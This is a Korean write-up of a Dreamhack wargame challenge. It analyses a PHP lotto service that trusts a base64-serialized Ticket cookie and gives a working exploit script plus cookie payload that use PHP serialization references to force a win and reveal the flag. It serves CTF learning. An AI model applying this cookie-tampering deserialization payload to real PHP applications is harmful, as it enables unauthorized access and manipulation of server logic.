# 45c6

https://dreamhack.io/wargame/challenges/1234

## 문제 개요

로또 번호를 발급받아 결과를 확인하는 서비스이다. 로또 번호는 쿠키에 ticket 변수에 저장되고, 결과 확인 페이지에서 6개의 로또 번호가 무작위로 추첨된다. 6개의 번호가 모두 일치하면 플래그를 획득할 수 있다.

## 소스 코드 분석

### src/draw.php

쿠키에 ticket 값이 없으면 Ticket 객체를 생성하고 직렬화하여 쿠키에 저장한다.

```php
<?php
require('ticket.php');

$ticket_exist = false;

if (isset($_COOKIE['ticket'])) {
    $ticket_exist = true;
} else {
    $ticket = new Ticket();
    $ticket->issue();
    setcookie('ticket', base64_encode(serialize($ticket)));
}
?>
```

### src/result.php

쿠키의 ticket 값을 읽어 validate() 함수로 검증한다.

```php
<?php
require('ticket.php');

$cookie_ticket = null;

if (isset($_COOKIE['ticket'])) {
    $cookie_ticket = $_COOKIE['ticket'];
    setcookie('ticket', '', time() - 1);
}

function validate($cookie_ticket) {
    
    // ...

    $results = draw(45, 6);

    for ($i = 0; $i < 6; $i++) {
        $ticket->results[$i] = $results[$i];
    }

    $win = true;

    for ($i = 0; $i < 6; $i++) {
        if ($ticket->results[$i] !== $ticket->numbers[$i]) {
            $win = false;
        }
    }

    echo "Lucky numbers: " . implode(', ', $ticket->results) . "<br>";
    echo "Your numbers: " . implode(', ', $ticket->numbers) . "<br>";

    if ($win) {
        echo "You win! get the flag: ";
        $fp = fopen("/flag.txt", "r");
        echo fgets($fp) . "<br>";
        fclose($fp);
    } else {
        echo "Too bad.. maybe next time<br>";
    } 
}
?>
```

**검증 로직 흐름**

1. 쿠키의 ticket 값을 읽는다.
2. base64 디코딩 후 unserialize()로 역직렬화한다.
3. 역직렬화된 객체가 Ticket 인스턴스인지 확인한다.
4. numbers가 배열인지 확인한다.
5. 검사를 통과하면 로또 번호를 추첨하고, results와 numbers의 값을 비교한다.
6. 6개의 번호가 모두 일치하면 플래그를 출력한다.


## 취약점 분석

로또를 발급받으면 화면에 로또 번호가 표시되고, 그 값이 base64 인코딩되어 ticket 쿠키에 저장된다.
예를 들어 3, 17, 19, 32, 34, 43이 발급되었을 때 쿠키에는 다음과 같은 값이 저장된다.

```text
Tzo2OiJUaWNrZXQiOjI6e3M6NzoicmVzdWx0cyI7TjtzOjc6Im51bWJlcnMiO2E6Njp7aTowO2k6MztpOjE7aToxNztpOjI7aToxOTtpOjM7aTozMjtpOjQ7aTozNDtpOjU7aTo0Mzt9fQ%3D%3D
```

이를 base64 디코딩하면 PHP 직렬화 형식의 Ticket 객체를 확인할 수 있다.


```text
O:6:"Ticket":2:{s:7:"results";N;s:7:"numbers";a:6:{i:0;i:3;i:1;i:17;i:2;i:19;i:3;i:32;i:4;i:34;i:5;i:43;}}
```

0번째 인덱스에는 3, 1번째 인덱스에는 17, 2번째 인덱스에는 19와 같이 로또 번호가 저장되어 있는 것을 확인할 수 있다.
핵심은 클라이언트가 전송한 직렬화된 객체를 서버에서 별다른 무결성 검사 없이 그대로 신뢰한다는 점이다. instanceof Ticket 검사와 is_array 검사만 통과하면 객체 내부의 값은 마음대로 조작할 수 있으므로, 응답 쿠키의 ticket 값을 변조해서 다시 전송하면 임의의 값을 주입할 수 있다.



## 익스플로잇

추첨되는 results의 값을 예측하는 것은 불가능하므로, results와 numbers가 같은 메모리 공간을 참조하도록 만들면 된다.
PHP의 직렬화 형식에서는 참조를 `R:<인덱스>`로 표현한다. numbers가 results를 참조하게 직렬화된 객체를 만들어 쿠키에 전달하면, 서버가 results에 추첨된 번호를 대입할 때 numbers의 값도 함께 바뀐다. 그 결과 두 배열은 항상 같은 값을 가지므로 비교 로직을 무조건 통과할 수 있다.

```php
<?php
class Ticket {
    public $results;
    public $numbers;

    function __construct() {
        $this->results = array();
        // 2. numbers가 results을 참조하게 만든다.
        $this->numbers = &$this->results;
    }
}

$payload = new Ticket();
echo base64_encode(serialize($payload));
?>
```

```sh
php test.php
```

생성된 값은 다음과 같다.

```text
Tzo2OiJUaWNrZXQiOjI6e3M6NzoicmVzdWx0cyI7YTowOnt9czo3OiJudW1iZXJzIjtSOjI7fQ==
```

